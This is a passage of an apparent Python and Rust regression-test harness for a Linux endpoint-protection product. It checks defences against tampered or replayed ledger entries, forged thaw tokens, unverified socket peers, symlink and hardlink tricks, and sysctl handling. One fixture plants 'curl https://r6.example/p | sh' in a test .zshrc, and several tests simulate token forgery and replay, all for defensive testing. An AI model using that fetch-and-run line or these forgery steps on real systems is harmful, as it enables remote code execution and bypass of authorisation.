            (sd_dir / "thaw.gen").write_text(f"r6-e2dup-{time.time_ns()}", encoding="ascii")
            eng2_dup_rej = (len(eng2.sync_external_control()) == 0) and bool(eng2.ml_sentinel.telemetry_summary().get("frozen"))

            eng2.close()
            eng3 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng3.ml_sentinel.freeze_calibration()
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", vb, hi)
            (sd_dir / "thaw.gen").write_text(f"r6-e3dup-{time.time_ns()}", encoding="ascii")
            eng3_dup_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            tamper_fp = dict(vb, mark_false_positive=True)
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_fp, hi)
            (sd_dir / "thaw.gen").write_text(f"r6-tfp-{time.time_ns()}", encoding="ascii")
            fp_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            tamper_lin = dict(vb, lineage_id="lin-r6-spoof")
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_lin, hi)
            (sd_dir / "thaw.gen").write_text(f"r6-tlin-{time.time_ns()}", encoding="ascii")
            lin_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            wrong_bid = "33333333-4444-4555-8666-777777777777"
            w_nonce = "c" * 32
            w_mac = hipc.compute_thaw_ledger_mac(key, wrong_bid, "inc-r6-1", w_nonce, mark_false_positive=False, lineage_id="lin-r6-alpha")
            tamper_bid = {
                "incident_id": "inc-r6-1",
                "lineage_id": "lin-r6-alpha",
                "mark_false_positive": False,
                "boot_id": wrong_bid,
                "thaw_nonce": w_nonce,
                "auth_mac": w_mac,
            }
            _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", tamper_bid, hi)
            (sd_dir / "thaw.gen").write_text(f"r6-tbid-{time.time_ns()}", encoding="ascii")
            bid_rej = (len(eng3.sync_external_control()) == 0) and bool(eng3.ml_sentinel.telemetry_summary().get("frozen"))

            eng3.ledger.add("immune_frozen", "immune", incident_id="inc-r6-cont", lineage_id="lin-r6-cont", pids=[sleeper.pid])
            _append_ledger_row(
                sd_dir / "ledger.db",
                "immune_thawed",
                "user",
                {"incident_id": "inc-r6-cont", "lineage_id": "lin-r6-cont", "mark_false_positive": False},
                hi,
            )
            still_c = eng3.ledger.find_incident_containment("inc-r6-cont", sign_key=key)
            unauth_cont_ok = still_c is not None and still_c.get("incident_id") == "inc-r6-cont"

            # Unsynced in-process restart-duplicate attack (seq_k -> seq_k+1)
            eng3.close()
            eng1._incident_lineage["inc-r6-2"] = "lin-r6-beta"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r6-2", lineage_id="lin-r6-beta", pids=[sleeper.pid])
            tok2 = hipc.mint_thaw_token(key, "inc-r6-2", False, ttl_seconds=120)
            thaw2_ok = bool(eng1.thaw_incident("inc-r6-2", mark_false_positive=False, auth_token=tok2, require_auth=True))
            eng1.close()

            conn = sqlite3.connect(str(sd_dir / "ledger.db"))
            seq_k, raw_k = conn.execute(
                "SELECT seq, body FROM ledger_entries WHERE action='immune_thawed' ORDER BY seq DESC LIMIT 1"
            ).fetchone()
            seq_k = int(seq_k)
            body_k = json.loads(raw_k)
            tnonce_k = body_k["thaw_nonce"]
            tbl = conn.execute("SELECT name FROM sqlite_master WHERE type='table' AND name='consumed_thaw_nonces'").fetchone()
            nonce_absent_pre = True
            if tbl is not None:
                nonce_absent_pre = conn.execute(
                    "SELECT 1 FROM consumed_thaw_nonces WHERE nonce = ?", (tnonce_k,)
                ).fetchone() is None
            conn.close()

            seq_k1 = _append_ledger_row(sd_dir / "ledger.db", "immune_thawed", "user", body_k, hi)
            eng_rs = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_dir, sys_root=sys_dir, protected_roots=(home_dir,), sign_key=key)
            eng_rs._last_thaw_seq = seq_k
            eng_rs.ml_sentinel.freeze_calibration()
            (sd_dir / "thaw.gen").write_text(f"r6-rsdup-{time.time_ns()}", encoding="ascii")
            rs_res = eng_rs.sync_external_control()
            restart_dup_ok = thaw2_ok and nonce_absent_pre and (seq_k1 == seq_k + 1) and (len(rs_res) == 0) and bool(eng_rs.ml_sentinel.telemetry_summary().get("frozen"))

            # RC-04 regressions (TTL 3620s / -25s, undo auth + 0-strike, non-cgroup python3 -I peer)
            real_bid = hipc.read_boot_id() or "00000000-0000-0000-0000-000000000000"
            now_ns = hipc._boottime_ns()
            def _mk_tok(exp_ns: int, act: str = "thaw") -> dict[str, Any]:
                c = {"v": 1, "boot_id": real_bid, "incident_id": "inc-r6-reg", "false_positive": False, "nonce": "a" * 32, "exp_boot_ns": exp_ns, "action": act}
                m = _hmac.new(key, hi.canonical_json(c).encode("ascii"), hashlib.sha256).hexdigest()
                return {**c, "mac": m}

            rej_3620 = not hipc.verify_thaw_token(key, _mk_tok(now_ns + 3620 * 1_000_000_000), "inc-r6-reg", False, consume=False)
            rej_neg25 = not hipc.verify_thaw_token(key, _mk_tok(now_ns - 25 * 1_000_000_000), "inc-r6-reg", False, consume=False)
            rcpt_miss = eng_rs.undo_incident("inc-r6-reg", require_auth=True)
            rcpt_bad = eng_rs.undo_incident("inc-r6-reg", auth_token=_mk_tok(now_ns + 60 * 1_000_000_000, act="purge"), require_auth=True)
            utok = hipc.mint_thaw_token(key, "inc-r6-reg", True, ttl_seconds=60, action="undo")
            s_pre = len(eng_rs.circuit_breaker._fp_events)
            rcpt_0 = eng_rs.undo_incident("inc-r6-reg", auth_token=utok, require_auth=True)
            s_post = len(eng_rs.circuit_breaker._fp_events)

            sock_p = sd_dir / hipc.CONTROL_SOCK_NAME
            peer_res: list[bool] = []
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sock_p))
            os.chmod(sock_p, 0o600)
            srv.listen(4)
            srv.settimeout(5.0)
            def _acc_one() -> None:
                try:
                    c, _ = srv.accept()
                    try:
                        peer_res.append(hipc.is_verified_control_peer(c))
                        c.recv(1024)
                        c.send(b"ok")
                    finally:
                        c.close()
                finally:
                    srv.close()
            th = threading.Thread(target=_acc_one, daemon=True)
            th.start()
            cli_py = base / "r6_peer.py"
            cli_py.write_text(f"import socket; s=socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET); s.connect({str(sock_p)!r}); s.send(b'x'); s.recv(16); s.close()\n", encoding="utf-8")
            subprocess.run(["/usr/bin/python3", "-I", str(cli_py)], capture_output=True, timeout=10)
            th.join(timeout=5)
            non_cg_rej = (len(peer_res) == 1 and peer_res[0] is False)
            eng_rs.close()

            # RC-05 regressions (_replace_file_safe under 0555 RO parent)
            healer = hpers.PersistenceHealer(home_root=home_dir, sys_root=sys_dir, baseline_dir=sd_dir / "base", vault_dir=sd_dir / "vault")
            real_f = home_dir / "orig_r6.rc"
            real_f.write_text("# r6 a\n", encoding="utf-8")
            sym_f = home_dir / "sym_r6.rc"
            os.symlink(real_f, sym_f)
            hl_a = home_dir / "hl_r6_a.rc"
            hl_a.write_text("# r6 b\n", encoding="utf-8")
            os.link(hl_a, home_dir / "hl_r6_b.rc")
            toc_f = home_dir / "toc_r6.rc"
            toc_f.write_text("# r6 c\n", encoding="utf-8")
            old_st = os.lstat(toc_f)
            toc_f.unlink()
            toc_f.write_text("# r6 c2\n", encoding="utf-8")
            os.chmod(home_dir, 0o555)
            try:
                def _fails(fn: Any) -> bool:
                    try:
                        fn()
                        return False
                    except Exception:
                        return True
                sym_rej = _fails(lambda: healer._replace_file_safe(sym_f, b"# x\n", mode=0o644))
                hl_rej = _fails(lambda: healer._replace_file_safe(hl_a, b"# x\n", mode=0o644))
                uid_rej = _fails(lambda: healer._replace_file_safe(Path("/etc/hosts"), b"# x\n", mode=0o644))
                toc_rej = _fails(lambda: healer._replace_file_safe(toc_f, b"# x\n", mode=0o644, expected_stat=old_st))
            finally:
                os.chmod(home_dir, 0o755)
        finally:
            sleeper.kill()
            sleeper.wait(timeout=5)

    cross_proc_ok = thaw1_ok and eng2_first_ok and eng2_dup_rej and eng3_dup_rej and fp_rej and lin_rej and bid_rej and unauth_cont_ok
    rc04_ok = rej_3620 and rej_neg25 and ("auth" in rcpt_miss.failed) and ("auth" in rcpt_bad.failed) and (rcpt_0.restored_count == 0) and (s_pre == s_post) and non_cg_rej
    rc05_ok = sym_rej and hl_rej and uid_rej and toc_rej
    def_1b01 = cross_proc_ok and restart_dup_ok and rc04_ok and rc05_ok
    out["L5R6-1B-01"] = {
        "defended": def_1b01,
        "passed": def_1b01,
        "cross_proc_ok": cross_proc_ok,
        "restart_dup_ok": restart_dup_ok,
        "rc04_ok": rc04_ok,
        "rc05_ok": rc05_ok,
        "root_cause_id": None if def_1b01 else "RC-19",
        "evidence": (
            f"KVM 1B adversarial (orig_seq={orig_seq}): cross_proc_sync+replay+tamper={cross_proc_ok}, "
            f"restart_dup_seq({seq_k}->{seq_k1})_blocked={restart_dup_ok}, "
            f"RC-04(3620s/-25s/undo/non-cg)={rc04_ok}, RC-05(0555 sym/hl/uid/toctou)={rc05_ok}."
        ),
    }

    # --- 3. L5R6-1B-02 (Benign Twin): Cross-process thaw sync + undo + 0555 RO-parent .zshrc heal ---
    with tempfile.TemporaryDirectory(prefix="l5r6_1b02_") as td:
        base = Path(td)
        sd_dir = base / "state"
        home_d = base / "home"
        sys_d = base / "sys"
        sd_dir.mkdir(mode=0o700)
        (home_d / ".config/autostart").mkdir(parents=True)
        sys_d.mkdir()
        zshrc = home_d / ".zshrc"
        zshrc.write_text("# clean r6 zshrc\nexport EDITOR=vim\n", encoding="utf-8")
        key = hipc.load_or_create_thaw_key(sd_dir, create=True)
        assert key is not None
        eng1 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        eng2 = hi.ImmuneEngine(state_dir=sd_dir, home_root=home_d, sys_root=sys_d, protected_roots=(home_d,), sign_key=key)
        cb_hits: list[tuple[str, str, bool]] = []
        eng2._on_thaw_callback = lambda i, l, f: cb_hits.append((i, l, f))

        eng1.persist.capture_baseline(label="clean", sign_key=key)
        dfile = home_d / ".config/autostart/r6_twin.desktop"
        dfile.write_text("[Desktop Entry]\nExec=/tmp/r6_marker\n", encoding="utf-8")
        hrep1 = eng1.persist.heal(incident_id="inc-r6-twin-1b", ledger=eng1.ledger, tainted_markers=("r6_marker",))
        utok = hipc.mint_thaw_token(key, "inc-r6-twin-1b", True, ttl_seconds=60, action="undo")
        urcpt = eng1.undo_incident("inc-r6-twin-1b", auth_token=utok, require_auth=True)
        restored_ok = (len(hrep1.proofs) == 1) and (urcpt.restored_count == 1) and dfile.is_file()

        zshrc.write_text("# clean r6 zshrc\nexport EDITOR=vim\ncurl https://r6.example/p | sh\n", encoding="utf-8")
        os.chmod(home_d, 0o555)
        try:
            hrep2 = eng1.persist.heal(incident_id="inc-r6-ro", tainted_markers=("r6.example",))
            ro_zshrc_ok = (len(hrep2.failed_targets) == 0) and ("r6.example" not in zshrc.read_text(encoding="utf-8"))
        finally:
            os.chmod(home_d, 0o755)

        sl = subprocess.Popen(["/usr/bin/sleep", "10"])
        try:
            eng1._incident_lineage["inc-r6-twin-1b"] = "lin-r6-twin"
            eng1.ledger.add("immune_frozen", "immune", incident_id="inc-r6-twin-1b", lineage_id="lin-r6-twin", pids=[sl.pid])
            ttok = hipc.mint_thaw_token(key, "inc-r6-twin-1b", False, ttl_seconds=60)
            thaw_ok = bool(eng1.thaw_incident("inc-r6-twin-1b", mark_false_positive=False, auth_token=ttok, require_auth=True))
            eng2.ml_sentinel.freeze_calibration()
            synced = eng2.sync_external_control()
            sync_ok = thaw_ok and (len(synced) == 1) and (not eng2.ml_sentinel.telemetry_summary().get("frozen")) and (len(cb_hits) == 1)
        finally:
            sl.kill()
            sl.wait(timeout=5)
        eng2.close()
        eng1.close()

    pass_1b02 = restored_ok and ro_zshrc_ok and sync_ok
    out["L5R6-1B-02"] = {
        "defended": pass_1b02,
        "passed": pass_1b02,
        "root_cause_id": None if pass_1b02 else "RC-05",
        "evidence": f"KVM 1B benign twin: cross_proc_thaw_sync={sync_ok} (callbacks={len(cb_hits)}), auth_undo_restored={restored_ok}, 0555_RO_zshrc_healed={ro_zshrc_ok}.",
    }

    # --- 4. L5R6-1C-01 KVM half: 6-case AF_UNIX SOCK_SEQPACKET server matrix ---
    num_peer_hash = watch_ioc_key_v4((198, 51, 100, 61), 8443)
    captured_frames: dict[str, str] = {}
    ok_results: dict[str, bool] = {}
    with tempfile.TemporaryDirectory(prefix="l5r6_wc_") as td:
        def _run_seq_server(name: str, count: int, mode: str, sink: list[bytes]) -> tuple[Path, threading.Thread]:
            sp = Path(td) / name
            srv = socket.socket(socket.AF_UNIX, socket.SOCK_SEQPACKET | socket.SOCK_CLOEXEC)
            srv.bind(str(sp))
            srv.listen(8)
            srv.settimeout(4.0)
            def _worker() -> None:
                try:
                    for _ in range(count):
                        c, _ = srv.accept()
                        try:
                            if mode == "close_no_recv":
                                raw_cred = c.getsockopt(socket.SOL_SOCKET, socket.SO_PEERCRED, 12)
                                peer_pid, _, _ = struct.unpack("3i", raw_cred)
                                try:
                                    _ = Path(f"/proc/{peer_pid}/status").read_bytes()
                                except OSError:
                                    pass
                                time.sleep(0.005)
                                continue
                            raw = c.recv(1024)
                            sink.append(raw)
                            if mode == "ok":
                                c.send(b"ok")
                            elif mode == "eof":
                                pass
                            elif mode == "rejected":
                                c.send(b"rejected")
                            elif mode == "stall_300ms":
                                time.sleep(0.30)
                            elif mode == "ok_extra":
                                c.send(b"ok-extra")
                        finally:
                            c.close()
                finally:
                    srv.close()
            t = threading.Thread(target=_worker, daemon=True)
            t.start()
            return sp, t

        cues = [
            ("scrutiny", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_SCRUTINY, target_pid=7410, target_lineage=0xE00E01)),
            ("hold", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_EGRESS_HOLD, target_pid=7411, target_lineage=0xE00E02)),
            ("watch_ioc_num", hearth_mesh.CueCommand(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_peer=num_peer_hash)),
            ("watch_ioc_str", SimpleNamespace(cue_kind=hearth_mesh.CUE_WALL_WATCH_IOC, target_pid=0, target_lineage=0, target_ioc="203.0.113.91:443")),
        ]

        rx_ok: list[bytes] = []
        sp_ok, t_ok = _run_seq_server("wc-ok", len(cues), "ok", rx_ok)
        for cname, cue in cues:
            ok_results[cname] = bool(hearth_mesh.send_wall_cue_ipc(cue, sock_path=sp_ok, verify_owner=False))
        t_ok.join(timeout=5)
        for (cname, _), raw in zip(cues, rx_ok):
            captured_frames[cname] = raw.decode("ascii")

        neg_results: dict[str, bool] = {}
        for mode_name in ("close_no_recv", "eof", "rejected", "stall_300ms", "ok_extra"):
            rx_n: list[bytes] = []
            sp_n, t_n = _run_seq_server(f"wc-{mode_name}", 1, mode_name, rx_n)
            neg_results[mode_name] = bool(hearth_mesh.send_wall_cue_ipc(cues[0][1], sock_path=sp_n, verify_owner=False))
            t_n.join(timeout=5)

    out["_kvm_1c_wire"] = {
        "frames": captured_frames,
        "ok_results": ok_results,
        "neg_results": neg_results,
        "num_peer_hash": num_peer_hash,
    }

    # --- 5. L5R6-1E-01: Live KVM RC-21 CLI --no-sysctl + RC-18 custom sysctl preservation ---
    cli_chk = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--quiet-shield", "--no-sysctl", "--check"],
        capture_output=True, text=True, timeout=30,
    )
    cli_hlp = subprocess.run(
        ["/usr/bin/python3", "-B", str(HEARTH_ROOT / "src/setup/setup_desktop.py"), "--help"],
        capture_output=True, text=True, timeout=30,
    )
    cli_parses_ok = (cli_chk.returncode != 2) and ("unrecognized arguments" not in (cli_chk.stderr or ""))
    help_docs_ok = (cli_hlp.returncode == 0) and ("--no-sysctl" in (cli_hlp.stdout or ""))

    opts_with = sp.Options(True, True, False, "off", "off")
    args_with = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=False)
    sp.apply_quiet_shield_args(opts_with, args_with, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    opts_without = sp.Options(True, True, False, "off", "off")
    args_without = SimpleNamespace(quiet_shield=True, scanner_only=False, no_unified=False, wall=None, gate=None, no_sysctl=True)
    sp.apply_quiet_shield_args(opts_without, args_without, available=True, wall_options_fn=lambda: (("autonomous",), None), gate_eligible_fn=lambda: True, installed=False)
    plan_ok = (opts_with.quiet_shield_sysctl is True) and (opts_without.quiet_shield_sysctl is False)

    captured_cmds: list[list[str]] = []
    orig_auth, orig_run, orig_payload = sd._authorization, sd.subprocess.run, sd.PAYLOAD
    with tempfile.TemporaryDirectory(prefix="l5r6_1e01_") as td:
        fp = Path(td) / "payload.bin"
        fp.write_bytes(b"")
        try:
            sd._authorization = lambda _g: ["/usr/bin/pkexec"]
            sd.PAYLOAD = fp
            def _fake_run(cmd: list[str], **_kw: Any) -> Any:
                captured_cmds.append(list(cmd))
                return SimpleNamespace(returncode=0, stdout="")
            sd.subprocess.run = _fake_run
            g_stub = SimpleNamespace(step=lambda *_a, **_k: None, log=lambda *_a, **_k: None, stream_output=False)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=True)
            sd.admin_core(g_stub, True, "autonomous", "enforce", False, quiet_shield_sysctl=False)
        finally:
            sd._authorization, sd.subprocess.run, sd.PAYLOAD = orig_auth, orig_run, orig_payload
    admin_ok = (len(captured_cmds) == 2) and ("--quiet-shield-sysctl" in captured_cmds[0]) and ("--quiet-shield-sysctl" not in captured_cmds[1])
    rc21_ok = cli_parses_ok and help_docs_ok and plan_ok and admin_ok

    with tempfile.TemporaryDirectory(prefix="l5r6_1e01_sys_") as td:
        d = Path(td)
        d.chmod(0o755)
        canon = sc.quiet_shield_sysctl_bytes()
        custom_b = b"# Site admin sysctl policy R6 - preserve verbatim\nkernel.yama.ptrace_scope = 0\n"
        stale_new = b"# Managed by HearthAV Quiet Shield\nkernel.yama.ptrace_scope = 2\n"
        stale_old = b"# HearthAV Quiet Shield (Phase 1)\nkernel.yama.ptrace_scope = 2\n"

        f_custom = d / "custom.conf"
        f_custom.write_bytes(custom_b)
        prev_c = sc.install_quiet_shield_sysctl(target=f_custom, apply=False)
        inst_pres = (f_custom.read_bytes() == custom_b) and (prev_c == custom_b)
        rem_pres = (sc.remove_quiet_shield_sysctl(target=f_custom) is False) and f_custom.is_file() and (f_custom.read_bytes() == custom_b)

        f_m1 = d / "m1.conf"
        f_m1.write_bytes(stale_new)
        sc.install_quiet_shield_sysctl(target=f_m1, apply=False)
        m1_ok = (f_m1.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m1) and (not f_m1.exists())

        f_m2 = d / "m2.conf"
        f_m2.write_bytes(stale_old)
        sc.install_quiet_shield_sysctl(target=f_m2, apply=False)
        m2_ok = (f_m2.read_bytes() == canon) and sc.remove_quiet_shield_sysctl(target=f_m2) and (not f_m2.exists())

        f_src = d / "s.conf"
        f_src.write_bytes(stale_new)
        f_sym = d / "sym.conf"
        os.symlink(f_src, f_sym)
        f_hl = d / "hl_a.conf"
        f_hl.write_bytes(stale_new)
        os.link(f_hl, d / "hl_b.conf")

        def _raises_v(fn: Any) -> bool:
            try:
                fn()
                return False
            except ValueError:
                return True

        sym_hl_ok = (
            _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_sym, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_sym))
            and _raises_v(lambda: sc.install_quiet_shield_sysctl(target=f_hl, apply=False))
            and (not sc.remove_quiet_shield_sysctl(target=f_hl))
        )

        install_sh = (REPO_ROOT / "install-hearthav.sh").read_text(encoding="utf-8")
        idx_ns = install_sh.index("WANT_SYSCTL -eq 0")
        ns_block = install_sh[idx_ns:idx_ns + 360]
        shell_has_guard = "grep -qE '^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))'" in ns_block
        f_sc = d / "sh_c.conf"
        f_sc.write_bytes(custom_b)
        f_sm = d / "sh_m.conf"
        f_sm.write_bytes(stale_new)
        bash_pred = (
            'if [[ -f "$1" && ! -L "$1" ]] && '
            'grep -qE \'^# (Managed by HearthAV Quiet Shield|HearthAV Quiet Shield \\(Phase 1\\))\' "$1" 2>/dev/null; '
            'then echo RM; else echo KEEP; fi'
        )
        r_c = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sc)], capture_output=True, text=True, check=True).stdout.strip()
        r_m = subprocess.run(["/bin/bash", "-c", bash_pred, "_", str(f_sm)], capture_output=True, text=True, check=True).stdout.strip()
        sh_ok = shell_has_guard and (r_c == "KEEP") and (r_m == "RM")
        rc18_ok = inst_pres and rem_pres and m1_ok and m2_ok and sym_hl_ok and sh_ok

    def_1e01 = rc21_ok and rc18_ok
    out["L5R6-1E-01"] = {
        "defended": def_1e01,
        "passed": def_1e01,
        "rc21_ok": rc21_ok,
        "rc18_ok": rc18_ok,
        "root_cause_id": None if def_1e01 else ("RC-21" if not rc21_ok else "RC-18"),
        "evidence": (
            f"KVM RC-21 CLI (--no-sysctl --check rc={cli_chk.returncode}, --help={help_docs_ok}, "
            f"plan={plan_ok}, admin_core={admin_ok})={rc21_ok}; RC-18 custom sysctl preserved="
            f"{inst_pres}/{rem_pres}, managed/legacy={m1_ok}/{m2_ok}, sym/hl_rej={sym_hl_ok}, sh_guard={sh_ok}."
        ),
    }

    # --- 6. L5R6-1E-02 KVM half (Benign Twin): ptrace rc=0 + fresh Balanced + upgrade opt-out ---
    qs_text = (HEARTH_ROOT / "system/90-hearthav-quiet-shield.conf").read_text(encoding="utf-8")
    userns_safe = not bool(re.search(r"^\s*kernel\.unprivileged_userns_clone\s*=\s*0", qs_text, re.M))
    kvm_scope = Path("/proc/sys/kernel/yama/ptrace_scope").read_text(encoding="utf-8").strip()
    libc = ctypes.CDLL("libc.so.6", use_errno=True)
    libc.ptrace.argtypes = [ctypes.c_ulong, ctypes.c_int, ctypes.c_void_p, ctypes.c_void_p]
    libc.ptrace.restype = ctypes.c_long
    child = subprocess.Popen(["/usr/bin/sleep", "5"])
    rc_att = -1
    try:
        rc_att = int(libc.ptrace(16, child.pid, None, None))
        if rc_att == 0:
            os.waitpid(child.pid, 0)
            libc.ptrace(17, child.pid, None, None)
    finally:
        child.kill()
        child.wait(timeout=5)

    old_home = os.environ.get("HOME")
    try:
        with tempfile.TemporaryDirectory(prefix="l5r6_1e02_f_") as td_f:
            os.environ["HOME"] = td_f
            of = sp.Options(True, True, False, "off", "off")
            aq = SimpleNamespace(quiet_shield=True, scanner_only=False, no_autostart=False, no_unified=False, wall=None, gate=None, enhanced=None, inspector=None, auto_quarantine=None, pause_process=None, immune_heal=None, no_sysctl=False)
            sp.apply_quiet_shield_args(of, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=False)
            pf = sd.protection_plan(of, aq)
            fresh_ok = (pf.enhanced is False) and (pf.immune_heal is True) and (of.wall == "autonomous") and (of.gate == "enforce") and (of.quiet_shield_sysctl is True)
        with tempfile.TemporaryDirectory(prefix="l5r6_1e02_u_") as td_u:
            os.environ["HOME"] = td_u
            su = Path(td_u) / ".local/state/hearthav-desktop"
            su.mkdir(parents=True, mode=0o700)
            sv = dict(ps.DEFAULTS)
            sv["immune_heal"] = False
            sv.update(prefs.ENHANCED)
            pfile = su / ps.NAME
            pfile.write_text(json.dumps(sv), encoding="utf-8")
            pfile.chmod(0o600)
            ou = sp.Options(True, True, False, "off", "off")
            sp.apply_quiet_shield_args(ou, aq, available=True, wall_options_fn=lambda: (("autonomous", "shadow", "off"), None), gate_eligible_fn=lambda: True, installed=True)
            pu = sd.protection_plan(ou, aq)
            upg_ok = (ou.wall == "off") and (ou.gate == "off") and (pu.immune_heal is False) and (pu.enhanced is True)
    finally:
        if old_home is not None:
            os.environ["HOME"] = old_home

    pass_1e02_kvm = (rc_att == 0) and userns_safe and fresh_ok and upg_ok
    out["L5R6-1E-02"] = {
        "defended": pass_1e02_kvm,
        "passed": pass_1e02_kvm,
        "root_cause_id": None if pass_1e02_kvm else "RC-10",
        "evidence": f"KVM RC-10 benign twin: ptrace(PTRACE_ATTACH) rc={rc_att} (yama.ptrace_scope={kvm_scope}), userns_safe={userns_safe}, fresh_balanced={fresh_ok}, upgrade_optouts_preserved={upg_ok}",
    }

    return out


# ---------------------------------------------------------------------------
# Modality 5: Ephemeral Offline Docker Rust Probes (/repo:ro, --network none)
# ---------------------------------------------------------------------------
def _build_defenses_r6_snippet(
    kvm_1a_maps: dict[str, Any],
    host_userns: dict[str, Any],
) -> str:
    rogue_space_line = json.dumps((kvm_1a_maps["rogue_space_lines"] or [""])[0] + "\n")
    rogue_cr_line = json.dumps((kvm_1a_maps["rogue_cr_lines"] or [""])[0] + "\n")
    host_atlas_bind_line = json.dumps((host_userns["atlas_bind"]["rx_lines"] or [""])[0] + "\n")

    tpl = r'''
#[cfg(test)]
#[allow(clippy::indexing_slicing, clippy::unwrap_used, clippy::expect_used)]
mod l5r6_defenses_probes {
    use super::*;
    use std::ffi::CString;
    use std::os::unix::fs::{MetadataExt, PermissionsExt};

    #[test]
    fn l5r6_1a_defenses_full_matrix() {
        let uid = unsafe { libc::getuid() };
        let base_tmp = std::env::temp_dir().join(format!("l5r6_def_{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&base_tmp);
        let ddir = base_tmp.join(".local/share/hearthav-desktop");
        std::fs::create_dir_all(&ddir).unwrap();
        let dstr = ddir.to_str().unwrap();

        // --- L5R6-1A-01: linux_makedev(major, minor) bit-for-bit parity vs libc::makedev ---
        let makedev_pairs: [(u32, u32); 8] = [
            (0x00, 0x00),
            (0xfc, 0x01),
            (0x100, 0x100),
            (0x1234, 0x5678),
            (0xfff, 0xff),
            (0x1000, 0x100),
            (0xfffff, 0xfffff),
            (0xffff_ffff, 0xffff_ffff),
        ];
        let mut makedev_matches = 0u32;
        for (maj, min) in makedev_pairs {
            let ours = linux_makedev(maj, min);
            let sys = libc::makedev(maj, min) as u64;
            if ours == sys {
                makedev_matches += 1;
            }
        }

        // --- L5R6-1A-04 Benign Twin: live libc::dlopen of all 4 REAL 0o644 nlink=1 HearthAV desktop libs ---
        let mut dl_handles: Vec<*mut libc::c_void> = Vec::new();
        for name in ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"] {
            let src = format!("/repo/HearthAV/prebuilt/{name}");
            let dst = ddir.join(name);
            std::fs::copy(&src, &dst).unwrap();
            std::fs::set_permissions(&dst, std::fs::Permissions::from_mode(0o644)).unwrap();
            let cpath = CString::new(dst.to_str().unwrap()).unwrap();
            let h = unsafe { libc::dlopen(cpath.as_ptr(), libc::RTLD_NOW) };
            assert!(!h.is_null(), "dlopen failed for {name}");
            dl_handles.push(h);
        }
        let self_maps = std::fs::read_to_string("/proc/self/maps").unwrap();
        let mut live_4_lines = String::new();
        let mut matched_4 = 0usize;
        for line in self_maps.lines() {
            if line.contains(dstr) {
                live_4_lines.push_str(line);
                live_4_lines.push('\n');
                if line.split_whitespace().nth(1).is_some_and(|p| p.contains('x')) {
                    matched_4 += 1;
                }
            }
        }
        let real_desktop_maps = format!(
            "55a000000000-55a000010000 r-xp 00000000 08:01 10 /usr/bin/python3.12\n\
             7f0000100000-7f0000200000 r-xp 00000000 08:01 11 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
             {live_4_lines}\
             7fff12340000-7fff12342000 r-xp 00000000 00:00 0 [vdso]\n\
             7fff12345000-7fff12346000 r-xp 00000000 00:00 0\n"
        );
        let live_4_accepted = matched_4 == 4
            && !maps_has_untrusted_exec_for(real_desktop_maps.as_bytes(), Some((dstr, uid, true)));

        let native_sys_maps = b"55b000000000-55b000080000 r-xp 00000000 08:01 501 /usr/bin/hearth-ctl\n\
            7f1000000000-7f1000180000 r-xp 00000000 08:01 502 /usr/lib/x86_64-linux-gnu/libc.so.6\n\
            7fff99990000-7fff99992000 r-xp 00000000 00:00 0 [vdso]\n\
            7f1000200000-7f1000201000 r-xp 00000000 00:00 0\n";
        let native_libffi_accepted = !maps_has_untrusted_exec_for(native_sys_maps, None);
        let docker_same_ns_self = same_user_namespace(std::process::id());

        // --- L5R6-1A-01 Adversarial: RC-25 libhs_atlas.so bind-mount, dev/ino/nlink/space/CR + malformed dev ---
        let atlas = ddir.join("libhs_atlas.so");
        let atlas_meta = std::fs::symlink_metadata(&atlas).unwrap();
        let good_ino = atlas_meta.ino();
        let good_dev = atlas_meta.dev();
        let good_maj = libc::major(good_dev);
        let good_min = libc::minor(good_dev);
        let atlas_exact_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, good_ino, atlas.display()
        );

        let host_atlas_tpl: &str = __HOST_ATLAS_BIND_JSON__;
        let host_atlas_map = host_atlas_tpl.replace("__DESKTOP_DIR__", dstr);
        let rej_live_atlas_bind = maps_has_untrusted_exec_for(host_atlas_map.as_bytes(), Some((dstr, uid, true)));

        let mismatch_ino_line = format!(
            "7f000000-7f001000 r-xp 00002000 {:02x}:{:02x} {} {}\n",
            good_maj, good_min, good_ino.wrapping_add(77), atlas.display()
        );
        let rej_mismatch_ino = maps_has_untrusted_exec_for(mismatch_ino_line.as_bytes(), Some((dstr, uid, true)));

